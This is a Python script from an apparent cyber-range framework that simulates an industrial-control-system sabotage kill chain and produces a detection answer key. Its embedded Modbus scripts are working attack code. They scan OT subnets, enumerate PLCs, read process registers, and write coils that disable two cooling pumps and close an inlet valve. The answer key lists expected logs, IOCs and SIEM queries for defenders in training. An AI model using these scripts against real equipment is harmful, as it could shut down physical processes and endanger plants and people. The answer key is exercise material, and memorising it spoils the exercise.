#!/usr/bin/env python3
# attack-sim/killchains/ot_sabotage.py
"""
OT Sabotage Kill-Chain

Simulates: IT Compromise -> OT Discovery -> PLC Enumeration -> Process Manipulation

Timeline: 20-60 minutes depending on difficulty
"""

import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).parent.parent))

from lib.config import Config
from lib.difficulty import DifficultyProfile
from lib.logging import AttackLogger
from lib.executor import AttackExecutor


SCENARIO_NAME = "OT Sabotage"

# Embedded Modbus scripts for attack execution
MODBUS_ENUM_SCRIPT = """
from pymodbus.client import ModbusTcpClient
import sys
host = sys.argv[1]
client = ModbusTcpClient(host, port=502)
if client.connect():
    print(f"[+] Modbus service active on {host}:502")
    client.close()
else:
    print(f"[-] No Modbus service on {host}")
    sys.exit(1)
"""

MODBUS_READ_SCRIPT = """
from pymodbus.client import ModbusTcpClient
from pymodbus.constants import Endian
from pymodbus.payload import BinaryPayloadDecoder
import sys

def read_float(client, address):
    result = client.read_holding_registers(address, 2)
    if result.isError():
        return None
    decoder = BinaryPayloadDecoder.fromRegisters(result.registers, byteorder=Endian.BIG, wordorder=Endian.BIG)
    return decoder.decode_32bit_float()

host = sys.argv[1]
client = ModbusTcpClient(host, port=502)
if not client.connect():
    sys.exit(1)

print(f"[*] Reading process data from {host}...")
for addr in range(0, 10, 2):
    value = read_float(client, addr)
    if value:
        print(f"  Register {addr}: {value:.2f}")

result = client.read_coils(0, 5)
if not result.isError():
    for i, val in enumerate(result.bits[:5]):
        print(f"  Coil {i}: {'ON' if val else 'OFF'}")

client.close()
"""

MODBUS_SABOTAGE_SCRIPT = """
from pymodbus.client import ModbusTcpClient
import sys

host = sys.argv[1]
client = ModbusTcpClient(host, port=502)
if not client.connect():
    print("[-] Connection failed")
    sys.exit(1)

print("[!] EXECUTING SABOTAGE ACTIONS")
print("[*] Disabling pump 1...")
client.write_coil(0, False)

print("[*] Disabling pump 2...")
client.write_coil(1, False)

print("[*] Closing inlet valve...")
client.write_coil(2, False)

print("[+] Sabotage complete - cooling system disabled")
client.close()
"""


def run(
    config: Config,
    difficulty: DifficultyProfile,
    logger: AttackLogger,
    dry_run: bool = False,
    output_callback=print,
) -> bool:
    """Execute the OT sabotage kill-chain."""
    executor = AttackExecutor(difficulty, logger, dry_run, output_callback)
    corp_domain = config.corporate_domain
    ot_domain = config.ot_domain

    output_callback("=" * 60)
    output_callback(f"  {SCENARIO_NAME}")
    output_callback(f"  Corporate Domain: {corp_domain.name}")
    output_callback(f"  OT Domain: {ot_domain.name}")
    output_callback(f"  Difficulty: {difficulty.level.value}")
    output_callback("=" * 60)

    # Get credentials
    _, username, password = config.get_user_creds("esn.local", "low_priv")
    plcs = config.get_ot_targets()

    if not plcs:
        output_callback("[-] No OT targets configured!")
        return False

    # Stage 1: Initial IT Foothold (simulated)
    output_callback("\n[STAGE 1] Initial Access - IT Network Foothold")
    output_callback(f"    Compromised user: {username}@{corp_domain.name}")
    logger.log_step(
        technique_id="T1566",
        technique_name="Phishing (Simulated)",
        tool="N/A",
        command="[Simulated phishing - credential obtained]",
        success=True,
    )
    difficulty.delay(0.5)

    # Stage 2: Discovery - Identify OT network
    output_callback("\n[STAGE 2] Discovery - OT Network Identification")
    output_callback("    Scanning internal networks for ICS devices...")

    # Scan OT subnets
    for subnet in ["10.10.20.0/24", "10.10.30.0/24"]:
        scan_args = [
            "-sn", "-PS502",
            "--min-rate", "100",
            subnet,
        ]
        executor.run(
            technique_id="T0846",
            technique_name="Remote System Discovery (OT)",
            tool="nmap",
            args=scan_args,
        )

    # Stage 3: PLC Enumeration
    output_callback("\n[STAGE 3] OT Discovery - PLC Enumeration")

    # Write script
    script_path = "/tmp/modbus_enum.py"
    if not dry_run:
        with open(script_path, "w") as f:
            f.write(MODBUS_ENUM_SCRIPT)

    for plc in plcs:
        output_callback(f"    Probing {plc['name']} ({plc['ip']})...")

        result = executor.run(
            technique_id="T0846",
            technique_name="Modbus Discovery",
            tool="python3",
            args=[script_path, plc["ip"]],
        )

        if result.success:
            logger.log_finding(
                technique_id="T0846",
                finding_type="plc_discovered",
                data={"host": plc["ip"], "name": plc["name"], "port": 502},
            )

    difficulty.delay(1.0)

    # Stage 4: Process Data Collection
    output_callback("\n[STAGE 4] Collection - Process Data Reconnaissance")

    read_script_path = "/tmp/modbus_read.py"
    if not dry_run:
        with open(read_script_path, "w") as f:
            f.write(MODBUS_READ_SCRIPT)

    target_plc = plcs[0]  # Target first PLC (cooling system)
    output_callback(f"    Reading process data from {target_plc['name']}...")

    read_result = executor.run(
        technique_id="T0861",
        technique_name="Point & Tag Identification",
        tool="python3",
        args=[read_script_path, target_plc["ip"]],
    )

    difficulty.delay(1.5)

    # Stage 5: Impact - Sabotage
    output_callback("\n[STAGE 5] Impact - Process Sabotage")
    output_callback(f"    Target: {target_plc['name']} - Cooling Water System")
    output_callback("    [!] WARNING: Executing destructive actions!")

    sabotage_script_path = "/tmp/modbus_sabotage.py"
    if not dry_run:
        with open(sabotage_script_path, "w") as f:
            f.write(MODBUS_SABOTAGE_SCRIPT)

    sabotage_result = executor.run(
        technique_id="T0855",
        technique_name="Unauthorized Command Message",
        tool="python3",
        args=[sabotage_script_path, target_plc["ip"]],
    )

    logger.log_finding(
        technique_id="T0855",
        finding_type="ot_sabotage",
        data={
            "target": target_plc["ip"],
            "process": "Cooling Water System",
            "actions": [
                "Pump 1 disabled",
                "Pump 2 disabled",
                "Inlet valve closed",
            ],
            "impact": "Loss of cooling capacity",
        },
    )

    # Summary
    output_callback("\n" + "=" * 60)
    output_callback("  SCENARIO COMPLETE - OT SABOTAGE")
    output_callback("=" * 60)
    output_callback(f"  Initial Access: IT network via phishing")
    output_callback(f"  Pivoted to: OT network ({target_plc['ip']})")
    output_callback(f"  Impact: Cooling system disabled")
    output_callback("  ICS MITRE ATT&CK Techniques:")
    output_callback("    - T0846: Remote System Discovery")
    output_callback("    - T0861: Point & Tag Identification")
    output_callback("    - T0855: Unauthorized Command Message")

    # Generate answer key
    logger.log_answer_key(
        technique_id="OT_SABOTAGE_CHAIN",
        technique_name=SCENARIO_NAME,
        expected_logs=[
            "network_scan_to_ot_subnet",
            "zeek_modbus_connection",
            "zeek_modbus_read_holding_registers",
            "zeek_modbus_read_coils",
            "zeek_modbus_write_single_coil",
            "ICS::Modbus_Unauthorized_Client",
            "ICS::Modbus_Coil_Write",
        ],
        iocs=[
            "Network scan from corporate to OT subnet",
            f"Modbus connections to {target_plc['ip']}:502",
            "Modbus function codes: 0x03 (read), 0x01 (read coils), 0x05 (write coil)",
            "Coil writes setting values to 0 (OFF)",
        ],
        sample_queries=[
            "source.ip:10.10.99.* AND destination.port:502",
            "zeek.notice.note:ICS::Modbus_Unauthorized_Client",
            "zeek.notice.note:ICS::Modbus_Coil_Write",
            "zeek.modbus.function_code:(3 OR 5)",
        ],
    )

    return sabotage_result.success


def main():
    import argparse
    parser = argparse.ArgumentParser(description=SCENARIO_NAME)
    parser.add_argument("--difficulty", "-d", choices=["easy", "medium", "hard"], default="medium")
    parser.add_argument("--dry-run", action="store_true")
    parser.add_argument("--config", "-c", default="/opt/attack-sim/config.yml")
    args = parser.parse_args()

    config = Config.load(args.config)
    difficulty = DifficultyProfile(args.difficulty)
    logger = AttackLogger()

    logger.start_scenario(SCENARIO_NAME, args.difficulty, "OT Network", args.dry_run)
    success = run(config, difficulty, logger, args.dry_run)
    log_path, answer_path = logger.finish_scenario()

    print(f"\n[*] Log saved to: {log_path}")
    print(f"[*] Answer key: {answer_path}")
    return 0 if success else 1


if __name__ == "__main__":
    sys.exit(main())
